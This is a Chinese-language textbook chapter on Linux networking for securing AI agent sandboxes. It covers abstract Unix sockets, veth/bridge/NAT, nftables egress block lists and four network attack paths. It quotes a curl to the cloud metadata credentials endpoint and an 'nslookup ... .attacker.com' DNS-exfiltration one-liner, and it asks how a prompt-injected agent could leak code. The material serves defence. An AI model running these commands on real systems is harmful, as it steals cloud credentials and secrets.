# 第 5 章：Linux 网络基础：Socket、虚拟网卡、Bridge 与防火墙

## 本章学习目标

- 理解 Linux 网络协议栈、Socket 地址族（IPv4/IPv6 与常被忽视的 Unix Domain Socket / Abstract UDS）
- 彻底搞懂容器和沙箱虚拟网络的三剑客：`veth` pair、Linux Bridge、路由表与 NAT（MASQUERADE）
- 理解 Netfilter（`iptables` / `nftables`）的数据包流转路径，明白沙箱出网拦截的底层原理
- 识别 Agent 场景下最危险的网络威胁：云元数据 SSRF（`169.254.169.254`）、内网探测与 DNS 隧道外泄

---

## 5.1 Socket 不只是 TCP/UDP：容易漏防的 Unix Domain Socket

进程要进行网络或跨进程通信，几乎都通过 `socket(domain, type, protocol)` 创建套接字。从沙箱安全视角看，最关键的**地址族（domain）** 有两类：

1. **网络套接字：`AF_INET`（IPv4）与 `AF_INET6`（IPv6）**
   - 常见类型：`SOCK_STREAM`（TCP）、`SOCK_DGRAM`（UDP）、以及**高危的 `SOCK_RAW`**（原始套接字，可伪造 IP 包、嗅探流量，需要 `CAP_NET_RAW`）。
2. **Unix 域套接字（Unix Domain Socket, `AF_UNIX` / `AF_LOCAL`）**
   - 用于**同一台主机上**的进程间通信（IPC），不走网卡和 TCP/IP 协议栈，速度极快，常见例子包括 `/var/run/docker.sock`、`/run/dbus/system_bus_socket`、X11 `/tmp/.X11-unix/X0`。
   - **极大安全盲区——抽象命名空间 UDS（Abstract Unix Domain Socket）**：
     - 普通 UDS 绑定在文件系统路径上，受 Mount Namespace 和文件权限约束；
     - 但 Linux 支持一种以空字节 `\0` 开头的**抽象 UDS**（例如 `@/tmp/dbus-xxx`），它**不在文件系统中，不受文件系统权限和 Mount Namespace 约束**，而是绑定在 **Network Namespace** 上！
     - **教训**：如果一个本地沙箱只隔离了文件系统（Mount Namespace），却**共享了宿主机的 Network Namespace**，沙箱里的 Agent 依然可以连接到宿主机上监听的抽象 UDS 服务（如某些桌面代理、X11、D-Bus 或内部服务），实现越权通信！

查看当前命名空间内监听的 TCP/UDP 与 UDS 端口：
```bash
ss -tulnp   # 查看 TCP/UDP 监听
ss -xlp     # 查看 Unix Domain Socket（注意带 @ 前缀的即为抽象 UDS）
```

---

## 5.2 沙箱虚拟网络三剑客：`veth`、Bridge 与 NAT

在 Linux 里，当你给沙箱创建一个独立的 **Network Namespace**（第 6 章）时，里面默认是一片真空——只有一块处于 `DOWN` 状态的回环网卡 `lo`，没有任何网卡连向外界。

如果这个 Agent 沙箱**需要有限地访问外网**（比如拉取依赖或经由外部出口代理访问 API），Linux 如何把沙箱里的虚拟网络和宿主机接通？答案就是经典的三剑客：

```text
┌────────────────────────────┐          ┌──────────────────────────────────────────┐
│  沙箱 Network Namespace     │          │        宿主机 Root Network Namespace      │
│                            │          │                                          │
│  [Agent 进程]               │          │   ┌────────────────┐                     │
│       │                    │          │   │  Linux Bridge  │ (br0: 10.200.0.1/24)│
│       ▼                    │          │   └───┬────────┬───┘                     │
│  [eth0: 10.200.0.2/24] ◄═══╪═══veth═══╪══════►│vethA   │vethB (连向另一个沙箱)     │
│  默认路由 via 10.200.0.1    │   pair   │       └────────┘                         │
└────────────────────────────┘          │            │ 路由转发 (ip_forward=1)      │
                                        │            ▼                             │
                                        │   [Netfilter: FORWARD + NAT MASQUERADE]  │
                                        │            │                             │
                                        │            ▼                             │
                                        │   [eth0: 宿主机真实网卡] ──► 互联网/代理    │
                                        └──────────────────────────────────────────┘
```

### 逐个拆解这三个组件

1. **`veth` pair（虚拟以太网对）**
   - 永远成对出现，像一根虚拟网线的两端：往一端塞进的数据包，会原封不动从另一端出来。
   - 把一端留在宿主机（如 `veth-sbx1`），把另一端塞进沙箱的 Network Namespace 并改名为 `eth0`。
2. **Linux Bridge（虚拟二层交换机，如 `docker0` / `br0`）**
   - 当宿主机同时跑 100 个沙箱时，不可能为每个沙箱单独配点对点路由。建一个网桥 `br0`，把所有沙箱在宿主机那一侧的 `veth` 全部插在 `br0` 上，并给 `br0` 配一个网关 IP（如 `10.200.0.1/24`）。
   - **多租户隔离注意**：默认情况下，插在同一个 Bridge 上的两个沙箱（`10.200.0.2` 和 `10.200.0.3`）在二层是**互通的**！生产沙箱必须开启网桥端口隔离（`ip link set veth-sbx1 type bridge_slave isolated on`）或禁用 ICC（Inter-Container Communication），防止沙箱间横向攻击！
3. **路由转发与 NAT（`MASQUERADE`）**
   - 沙箱的私有 IP `10.200.0.2` 在公网上不可路由。
   - 宿主机开启 `net.ipv4.ip_forward = 1` 后，数据包从 `br0` 路由到宿主机出口网卡，经过 Netfilter 的 **SNAT / MASQUERADE** 把源 IP 改写成宿主机 IP 发往公网，回包时再根据连接跟踪表（`conntrack`）精准送回 `10.200.0.2`。

### 无特权环境的替代方案：`slirp4netns` / `pasta` 与 `vsock`

创建 `veth`、Bridge 和配置 `iptables` 在宿主机侧需要 `CAP_NET_ADMIN`（root 特权）。如果我们在 **Rootless（完全无特权）** 沙箱或 **MicroVM** 中怎么办？
- **`slirp4netns` / `pasta`（passt）**：在用户态通过 `TAP` 设备把沙箱网络数据包翻译成宿主机普通用户的常规 TCP/UDP Socket 连接，无需宿主机 root 权限；
- **完全断网 + `vsock` / Unix Socket 代理隧道（现代 Agent 沙箱最佳实践！）**：沙箱内部**根本不配 `veth` 和公网路由**，连 IP 协议栈都不给通外网；所有合法 HTTP/HTTPS 请求只能通过挂载进来的 Unix Socket 或 MicroVM 的 `virtio-vsock` 通道交给宿主机代理转发（第 16 章深度展开）。

---

## 5.3 Netfilter、`iptables` 与 `nftables`：数据包安检站

Linux 内核网络协议栈内部嵌入了一套名为 **Netfilter** 的钩子框架（Hooks），`iptables`（经典接口）和 `nftables`（现代统一替代品）都是操作它的用户态工具。

沙箱流量在宿主机上最核心的三条链（Chains）：
- **`INPUT`**：目标是**宿主机本机**的流量（例如沙箱试图访问宿主机 `10.200.0.1` 上监听的 Redis、SSH、Kubelet！必须默认 `DROP`！）；
- **`FORWARD`**：从沙箱经宿主机**转发到外部或其他网段**的流量（在这里封禁内网 RFC1918 网段与云元数据 IP）；
- **`POSTROUTING`（nat 表）**：出宿主机网卡前做源地址转换（`MASQUERADE`）。

### 一段典型的沙箱防内网/防 SSRF 的 `nftables` 思路示例

```nft
table inet sandbox_egress {
    # 定义禁止沙箱访问的内网与元数据网段
    set blocked_ipv4 {
        type ipv4_addr
        flags interval
        elements = {
            10.0.0.0/8,          # RFC1918 内网
            172.16.0.0/12,       # RFC1918 内网
            192.168.0.0/16,      # RFC1918 内网
            169.254.0.0/16,      # 链路本地 & 云厂商元数据 (169.254.169.254)!
            100.64.0.0/10,       # CGNAT / 云内网 / Tailscale 等
            127.0.0.0/8          # 回环地址
        }
    }

    chain forward {
        type filter hook forward priority 0; policy accept;
        # 仅针对来自沙箱网桥 br-sbx 的出向流量做过滤
        iifname "br-sbx" ip daddr @blocked_ipv4 counter drop
        # 别忘了 IPv6！很多团队只封了 IPv4，结果被 IPv6 元数据 (fd00:ec2::254) 或 IPv4-mapped IPv6 绕过！
        iifname "br-sbx" ip6 daddr { ::1/128, fc00::/7, fe80::/10, ::ffff:0:0/96 } counter drop
    }
}
```

---

## 5.4 AI Agent 沙箱最致命的四大网络漏洞

1. **云元数据接口窃取（IMDS SSRF）**
   - 在 AWS/GCP/Azure/阿里云上，宿主机访问 `http://169.254.169.254/...` 可以获取挂载在宿主机实例上的 IAM 角色临时凭证。
   - 如果沙箱网络通过宿主机 NAT 直接转发，没有在 `FORWARD` 链封禁 `169.254.169.254`，且云主机未强制 IMDSv2（hop limit = 1），沙箱里的 Agent 一条 `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/` 就能接管整台云主机甚至整个云账号！
2. **宿主机回环与网桥网关暴露**
   - 宿主机上的服务如果监听在 `0.0.0.0:6379`（而不是 `127.0.0.1`），沙箱通过访问网桥网关 IP（如 `172.17.0.1:6379`）就能直连宿主机服务！因此宿主机的 `INPUT` 链对沙箱网桥接口应**默认拒绝**，仅放行明确需要的 DNS/代理端口。
3. **DNS 外泄通道（DNS Tunneling / Exfiltration）**
   - 很多团队在防火墙封死了 TCP 80/443，却放行了 UDP 53 以便做域名解析。
   - 攻击者只需执行 `nslookup $(cat secret | xxd -p).attacker.com`，敏感信息就会编码在子域名里，借道上游递归 DNS 服务器源源不断送到攻击者手上的权威 DNS 服务器！
   - **解法**：不要让沙箱直接对外发 UDP 53；所有外联（包括域名解析）统一收口到应用层代理，或仅允许解析白名单域名。
4. **IPv6 遗忘症**
   - 规则只写了 `iptables`（仅管 IPv4），漏写了 `ip6tables`，或者改用 `nftables` 时忘了建 `inet` 双栈表，导致攻击者通过 IPv6 或 `::ffff:169.254.169.254` 绕过拦截。

---

## 本章小结

- 隔离网络时除了 TCP/UDP，还要警惕绑定在 Network Namespace 上的**抽象 Unix Domain Socket**。
- Linux 容器与沙箱网络默认基于 `veth` pair + Bridge + 路由转发 + NAT 构建；多租户场景必须关闭沙箱间二层互通（Bridge port isolation）。
- 必须同时在 IPv4 与 IPv6 双栈封禁内网网段、宿主机网关非授权端口、云元数据地址（`169.254.169.254`）以及直连 UDP 53 DNS 外泄通道。
- 最高安全级别的做法是：沙箱内部**完全无外网路由**，一切外部请求经由 `vsock` / UDS 强制走宿主机侧受控代理（详见第 16 章）。

## 自测思考题

1. 为什么「只隔离了文件系统，没有隔离 Network Namespace」的沙箱，仍然可能和宿主机进程通信？
2. 如果宿主机上有两个 Agent 沙箱连在同一个 Linux Bridge `br0` 上，默认情况下沙箱 A 能扫描沙箱 B 的端口吗？怎么阻止？
3. 假设你用防火墙把所有 TCP 出网端口都封了，只留了 UDP 53 给 DNS 解析，被 Prompt Injection 的 Agent 还能把代码外泄出去吗？请描述具体原理。

---

上一章：[第 4 章：文件系统、inode、挂载树、DAC 权限与特权边界](04-filesystem-permissions-and-mounts.md) | 下一章：[第 6 章：Linux Namespaces 全解](../part2-kernel-isolation/06-namespaces.md)
